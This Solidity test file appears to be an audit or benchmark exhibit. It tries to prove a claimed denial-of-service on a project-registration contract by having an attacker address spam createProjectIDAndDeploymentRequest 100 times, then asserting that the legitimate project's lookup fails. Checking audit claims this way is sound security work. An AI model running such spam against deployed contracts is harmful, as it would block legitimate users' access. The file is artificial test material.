// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L06b1b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        // Legitimate user creates a project + deployment request.
        bytes32 legitProject = keccak256("legit");
        address legitUser = address(0xCAFE);
        vm.prank(legitUser);
        blueprint.createProjectIDAndDeploymentRequest(legitProject, base64Proposal, serverURL);

        bytes memory probeData = abi.encodeWithSignature("getProjectInfo(bytes32)", legitProject);
        (bool okBefore,) = _probe("getProjectInfo", address(blueprint), probeData);
        assertTrue(okBefore, "before failed");

        // Attack: spam createProjectIDAndDeploymentRequest. Each call needs a
        // fresh projectId because setProjectId requires projects[id].id == 0.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 100; i++) {
            bytes32 pid = keccak256(abi.encode("spam", i));
            blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL);
        }
        vm.stopPrank();

        // Claimed DoS: getProjectInfo on the legit project should now revert.
        (bool okAfter,) = _probe("getProjectInfo", address(blueprint), probeData);
        assertFalse(okAfter, "DoS did not occur");
    }
}
